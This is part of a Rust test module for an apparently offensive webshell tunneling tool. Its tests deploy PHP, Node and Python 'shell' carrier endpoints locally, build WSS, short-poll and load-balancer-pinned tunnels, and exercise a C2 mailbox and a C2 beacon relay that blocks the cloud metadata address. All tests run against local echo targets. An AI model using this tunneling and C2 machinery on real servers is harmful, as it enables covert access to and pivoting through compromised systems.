        let key = dir.join("key.pem");
        let generated = std::process::Command::new("openssl")
            .args([
                "req",
                "-x509",
                "-newkey",
                "rsa:2048",
                "-nodes",
                "-keyout",
                key.to_str().unwrap(),
                "-out",
                cert.to_str().unwrap(),
                "-days",
                "2",
                "-subj",
                "/CN=localhost",
                "-addext",
                "subjectAltName=IP:127.0.0.1,DNS:localhost",
            ])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .output()
            .expect("生成自签名测试证书");
        assert!(generated.status.success(), "openssl 自签名证书生成失败");
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .env("DSW_TLS_CERT", cert.to_str().unwrap())
            .env("DSW_TLS_KEY", key.to_str().unwrap())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立 TLS 隧道服务");
        assert!(
            crate::protocol::wait_tcp_ready(port, 10_000),
            "Node TLS 服务未就绪"
        );
        let settings = AppSettings {
            tls_verify: false,
            ..AppSettings::default()
        };
        let client = PhpCarrierClient::new(
            format!("https://127.0.0.1:{port}/shell.js"),
            token,
            &settings,
        );
        let probe = client.probe().expect("探测 HTTPS/WSS 载体");
        assert!(
            probe.upgrade_supported,
            "WSS Upgrade 应成功（HTTPS 独立服务）"
        );
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::FullDuplex);
        client.enable_full_duplex().expect("建立 WSS 全双工会话");
        assert!(client.is_full_duplex());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "WSS 健康检查应通过：{health:?}"
        );
        assert_eq!(health.mode, "full_duplex");
        assert_eq!(health.ws_closed, Some(false));

        let target = EchoTarget::start(b"WSS:");
        let reply = client
            .transact(&target.addr(), b"hello wss full duplex", 5000)
            .expect("经 WSS 完成小载荷往返");
        assert_eq!(reply, b"WSS:hello wss full duplex");
        let big_target = EchoTarget::start(b"WSSBIG:");
        let big = vec![b'z'; 160 * 1024];
        let big_reply = client
            .transact(&big_target.addr(), &big, 10_000)
            .expect("经 WSS 完成大载荷往返");
        assert_eq!(big_reply.len(), 7 + big.len());
        assert_eq!(&big_reply[..7], b"WSSBIG:");
        assert_eq!(&big_reply[7..], &big[..]);

        client.destroy();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn node_standalone_wss_strict_tls_with_custom_ca() {
        let openssl_ok = std::process::Command::new("openssl")
            .arg("version")
            .output()
            .map(|output| output.status.success())
            .unwrap_or(false);
        if !tool_available("node") || !openssl_ok {
            eprintln!("跳过：需要 node 与 openssl");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-wss-strict-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "wss-strict-tls-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let ca_key = dir.join("ca.key");
        let ca_cert = dir.join("ca.pem");
        let status = std::process::Command::new("openssl")
            .args([
                "req",
                "-x509",
                "-newkey",
                "rsa:2048",
                "-nodes",
                "-keyout",
                ca_key.to_str().unwrap(),
                "-out",
                ca_cert.to_str().unwrap(),
                "-days",
                "2",
                "-subj",
                "/CN=DoSword Test CA",
                "-addext",
                "basicConstraints=critical,CA:TRUE",
                "-addext",
                "keyUsage=critical,keyCertSign,cRLSign",
            ])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .expect("生成测试 CA");
        assert!(status.success(), "openssl 测试 CA 生成失败");
        let key = dir.join("key.pem");
        let csr = dir.join("server.csr");
        let cert = dir.join("cert.pem");
        let ext = dir.join("server.ext");
        std::fs::write(
            &ext,
            "subjectAltName=IP:127.0.0.1,DNS:localhost\nbasicConstraints=critical,CA:FALSE\nkeyUsage=critical,digitalSignature,keyEncipherment\nextendedKeyUsage=serverAuth\n",
        )
        .unwrap();
        let status = std::process::Command::new("openssl")
            .args([
                "req",
                "-newkey",
                "rsa:2048",
                "-nodes",
                "-keyout",
                key.to_str().unwrap(),
                "-out",
                csr.to_str().unwrap(),
                "-subj",
                "/CN=localhost",
            ])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .expect("生成服务端 CSR");
        assert!(status.success(), "openssl 服务端 CSR 生成失败");
        let status = std::process::Command::new("openssl")
            .args([
                "x509",
                "-req",
                "-in",
                csr.to_str().unwrap(),
                "-CA",
                ca_cert.to_str().unwrap(),
                "-CAkey",
                ca_key.to_str().unwrap(),
                "-CAcreateserial",
                "-out",
                cert.to_str().unwrap(),
                "-days",
                "2",
                "-sha256",
                "-extfile",
                ext.to_str().unwrap(),
            ])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .expect("签发服务端证书");
        assert!(status.success(), "openssl 服务端证书签发失败");
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .env("DSW_TLS_CERT", cert.to_str().unwrap())
            .env("DSW_TLS_KEY", key.to_str().unwrap())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立 TLS 隧道服务");
        assert!(
            crate::protocol::wait_tcp_ready(port, 10_000),
            "Node TLS 服务未就绪"
        );
        let endpoint = format!("https://127.0.0.1:{port}/shell.js");

        // 1) 仅开启严格校验、未信任测试 CA → 握手必须失败
        let strict_without_ca = AppSettings {
            tls_verify: true,
            ..AppSettings::default()
        };
        let untrusted = PhpCarrierClient::new(endpoint.clone(), token, &strict_without_ca);
        assert!(
            untrusted.probe().is_err(),
            "开启严格 TLS 但未信任测试 CA 时探测必须失败"
        );

        // 2) 开启严格校验 + 自定义 CA → HTTPS 探测与 WSS 全双工往返均成功
        let settings = AppSettings {
            tls_verify: true,
            tls_ca_file: Some(ca_cert.to_string_lossy().to_string()),
            ..AppSettings::default()
        };
        let client = PhpCarrierClient::new(endpoint, token, &settings);
        let probe = client
            .probe()
            .expect("严格 TLS + 自定义 CA 探测 HTTPS/WSS 载体");
        assert!(probe.upgrade_supported, "严格 TLS 下 WSS Upgrade 应成功");
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::FullDuplex);
        client.enable_full_duplex().expect("建立严格 TLS WSS 会话");
        assert!(client.is_full_duplex());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "严格 TLS WSS 健康检查应通过：{health:?}"
        );
        assert_eq!(health.mode, "full_duplex");
        let target = EchoTarget::start(b"STRICT:");
        let reply = client
            .transact(&target.addr(), b"hello strict wss", 5000)
            .expect("经严格 TLS WSS 完成小载荷往返");
        assert_eq!(reply, b"STRICT:hello strict wss");

        client.destroy();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn php_buffered_proxy_falls_back_to_short_poll_with_persistent_daemon() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-shortpoll-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let proxy = BufferingProxy::start(php.port);
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", proxy.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("经缓冲反代部署 PHP ShortPoll 载体");
        assert_eq!(deployed.decision.mode, CarrierMode::ShortPoll);
        assert!(deployed.persistent, "ShortPoll 需要常驻 PHP daemon");
        assert!(deployed.client.is_short_poll());

        let target = EchoTarget::start(b"SP:");
        let reply = deployed
            .client
            .transact(&target.addr(), b"hello short poll", 6000)
            .expect("ShortPoll 短轮询往返");
        assert_eq!(reply, b"SP:hello short poll");

        let target2 = EchoTarget::start(b"SP2:");
        let reply2 = deployed
            .client
            .transact(&target2.addr(), b"second short poll", 6000)
            .expect("ShortPoll 连续第二次往返");
        assert_eq!(reply2, b"SP2:second short poll");

        deployed.client.destroy();
        drop(proxy);
        drop(php);
    }

    #[test]
    fn lb_affinity_cookie_and_route_header_are_pinned() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir =
            std::env::temp_dir().join(format!("dsw-tunnel-lb-{}", uuid::Uuid::new_v4().simple()));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let proxy = StickyProxy::start(php.port);
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", proxy.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("经粘性 LB 反代部署 PHP 载体");
        assert_eq!(deployed.decision.mode, CarrierMode::DualChannel);
        assert!(deployed.persistent);

        let affinity = deployed.client.lb_affinity();
        assert_eq!(
            affinity.cookies.get("SERVERID").map(String::as_str),
            Some("node-A"),
            "应捕获 LB 粘性 Cookie"
        );
        assert_eq!(
            affinity.route_headers.get("x-lb-route").map(String::as_str),
            Some("pod-1"),
            "应捕获 LB 路由响应头"
        );
        assert!(affinity.captures >= 1);

        let target = EchoTarget::start(b"LB:");
        let reply = deployed
            .client
            .transact(&target.addr(), b"sticky request", 5000)
            .expect("固定亲和后经 LB 反代往返成功");
        assert_eq!(reply, b"LB:sticky request");

        let health = deployed.client.health_check();
        assert!(health.healthy && health.ok, "健康检查应通过：{health:?}");
        assert_eq!(health.mode, "dual_channel");
        assert!(health.persistent);
        assert_eq!(
            health.affinity.cookies.get("SERVERID").map(String::as_str),
            Some("node-A")
        );
        assert!(health.metrics.requests >= 1);

        let stats_text = reqwest::blocking::Client::new()
            .get(format!("http://127.0.0.1:{}/__stats", proxy.port))
            .timeout(Duration::from_secs(3))
            .send()
            .expect("读取代理统计")
            .text()
            .expect("统计文本");
        let stats: Value = serde_json::from_str(&stats_text).expect("统计 JSON");
        assert_eq!(stats["missing"].as_u64(), Some(0), "不应有缺少亲和的请求");
        assert!(
            stats["with_cookie"].as_u64().unwrap_or(0) >= 3,
            "后续请求应回带 Cookie 与路由头：{stats}"
        );
        assert!(stats["with_route"].as_u64().unwrap_or(0) >= 3, "{stats}");

        deployed.client.destroy();
        drop(proxy);
        drop(php);
    }

    #[test]
    fn c2_mailbox_round_trip_and_monotonic_ids() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-mailbox-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", php.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("部署 PHP 载体");

        assert!(deployed.client.c2_mailbox_put(&[]).is_err(), "空消息应拒绝");
        assert!(
            deployed
                .client
                .c2_mailbox_put(&vec![0u8; crate::tunnel::c2::MAX_C2_MESSAGE_BYTES + 1])
                .is_err(),
            "超限消息应拒绝"
        );

        let first = deployed.client.c2_mailbox_put(b"alpha").expect("put 1");
        let second = deployed.client.c2_mailbox_put(b"beta").expect("put 2");
        assert_eq!((first, second), (1, 2));
        let batch = deployed.client.c2_mailbox_get(0, 10).expect("get all");
        assert_eq!(batch.next_id, 2);
        assert_eq!(
            batch
                .messages
                .iter()
                .map(|message| (message.id, message.data.clone()))
                .collect::<Vec<_>>(),
            vec![(1, b"alpha".to_vec()), (2, b"beta".to_vec())]
        );
        let after = deployed.client.c2_mailbox_get(1, 10).expect("get after 1");
        assert_eq!(after.messages.len(), 1);
        assert_eq!(after.messages[0].data, b"beta");
        assert_eq!(after.next_id, 2);

        deployed.client.c2_mailbox_clear().expect("clear");
        let empty = deployed.client.c2_mailbox_get(0, 10).expect("get empty");
        assert!(empty.messages.is_empty());
        assert_eq!(empty.next_id, 0);
        let third = deployed.client.c2_mailbox_put(b"gamma").expect("put 3");
        assert_eq!(third, 3, "清空后 id 应保持单调递增");

        deployed.client.destroy();
        drop(php);
    }

    #[test]
    fn c2_mailbox_supports_python_and_node_cgi_runtimes() {
        for runtime in [TunnelRuntime::Python, TunnelRuntime::Node] {
            let Some((_server, deployed)) = deploy_cgi_runtime_carrier(runtime) else {
                eprintln!("跳过：{} 运行时依赖不可用", runtime.label());
                continue;
            };
            assert!(
                deployed.client.c2_mailbox_put(&[]).is_err(),
                "{} 端点应拒绝空消息",
                runtime.label()
            );
            assert!(
                deployed
                    .client
                    .c2_mailbox_put(&vec![0u8; crate::tunnel::c2::MAX_C2_MESSAGE_BYTES + 1])
                    .is_err(),
                "{} 端点应拒绝超限消息",
                runtime.label()
            );
            let first_payload = b"\x00alpha\xff".to_vec();
            let second_payload = b"beta\x00".to_vec();
            let first = deployed
                .client
                .c2_mailbox_put(&first_payload)
                .expect("put 1");
            let second = deployed
                .client
                .c2_mailbox_put(&second_payload)
                .expect("put 2");
            assert_eq!(
                (first, second),
                (1, 2),
                "{} 端点 id 应从 1 递增",
                runtime.label()
            );
            let batch = deployed.client.c2_mailbox_get(0, 10).expect("get all");
            assert_eq!(batch.next_id, 2);
            assert_eq!(
                batch
                    .messages
                    .iter()
                    .map(|message| (message.id, message.data.clone()))
                    .collect::<Vec<_>>(),
                vec![(1, first_payload.clone()), (2, second_payload.clone())]
            );
            let after = deployed.client.c2_mailbox_get(1, 10).expect("get after 1");
            assert_eq!(after.messages.len(), 1);
            assert_eq!(after.messages[0].data, second_payload);
            assert_eq!(after.next_id, 2);

            deployed.client.c2_mailbox_clear().expect("clear");
            let empty = deployed.client.c2_mailbox_get(0, 10).expect("get empty");
            assert!(empty.messages.is_empty());
            assert_eq!(empty.next_id, 0);
            let third = deployed.client.c2_mailbox_put(b"gamma").expect("put 3");
            assert_eq!(third, 3, "{} 端点清空后 id 应保持单调递增", runtime.label());
            deployed.client.destroy();
        }
    }

    #[test]
    fn transparent_c2_relay_bridges_fixed_target_and_blocks_metadata() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dummy_client = PhpCarrierClient::new(
            "http://127.0.0.1:1/.dsw_t_metadata.php",
            "token",
            &AppSettings::default(),
        );
        let err = crate::tunnel::socks5::TransparentTcpRelay::start(
            "tun_c2_meta".into(),
            dummy_client,
            crate::tunnel::socks5::TransparentRelayOptions {
                target: "169.254.169.254:80".into(),
                ..crate::tunnel::socks5::TransparentRelayOptions::default()
            },
        )
        .err()
        .expect("云元数据目标应被拦截");
        assert!(err.contains("拦截"), "{err}");

        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-c2relay-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", php.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("部署 PHP 载体");
        let target = EchoTarget::start(b"C2:");
        let relay = crate::tunnel::socks5::TransparentTcpRelay::start(
            "tun_c2_relay_test".into(),
            deployed.client.clone(),
            crate::tunnel::socks5::TransparentRelayOptions {
                target: target.addr(),
                window_ms: 2000,
                idle_timeout_secs: 5,
                ..crate::tunnel::socks5::TransparentRelayOptions::default()
            },
        )
        .expect("启动 C2 透明中继");
        let mut local = TcpStream::connect(("127.0.0.1", relay.port())).unwrap();
        local
            .set_read_timeout(Some(Duration::from_secs(10)))
            .unwrap();
        local
            .set_write_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        local.write_all(b"opaque-c2-beacon").unwrap();
        local.shutdown(std::net::Shutdown::Write).unwrap();
        let mut response = Vec::new();
        local.read_to_end(&mut response).unwrap();
        assert_eq!(response, b"C2:opaque-c2-beacon");

        relay.stop();
        deployed.client.destroy();
        drop(php);
    }

    #[test]
    fn carrier_health_tracks_rollovers_and_failures() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-health-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", php.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("部署 PHP 载体");

        let initial = deployed.client.health_check();
        assert!(initial.healthy && initial.ok, "{initial:?}");
        assert_eq!(initial.mode, "dual_channel");
        assert!(initial.persistent);
        assert_eq!(initial.ws_closed, None);
        assert_eq!(initial.metrics.failures, 0);

        let target1 = EchoTarget::start(b"H1:");
        assert_eq!(
            deployed
                .client
                .transact(&target1.addr(), b"first window", 5000)
                .unwrap(),
            b"H1:first window"
        );
        let target2 = EchoTarget::start(b"H2:");
        assert_eq!(
            deployed
                .client
                .transact(&target2.addr(), b"second window", 5000)
                .unwrap(),
            b"H2:second window"
        );
        let after = deployed.client.health_check();
        assert!(after.healthy && after.ok, "{after:?}");
        assert!(
            after.metrics.pull_windows >= 2,
            "应统计至少两个 pull 窗口：{after:?}"
        );
        assert!(
            after.metrics.rollovers >= 1,
            "常驻载体后续窗口应计入连接轮换：{after:?}"
        );
        assert_eq!(after.metrics.failures, 0);

        let broken = PhpCarrierClient::new(
            "http://127.0.0.1:1/.dsw_t_unreachable.php",
            "token",
            &settings,
        );
        let failed = broken.health_check();
        assert!(!failed.healthy && !failed.ok);
        assert!(failed.error.is_some());
        assert!(failed.metrics.failures >= 1);
        assert!(failed.metrics.consecutive_failures >= 1);

        deployed.client.destroy();
        drop(php);
    }
}
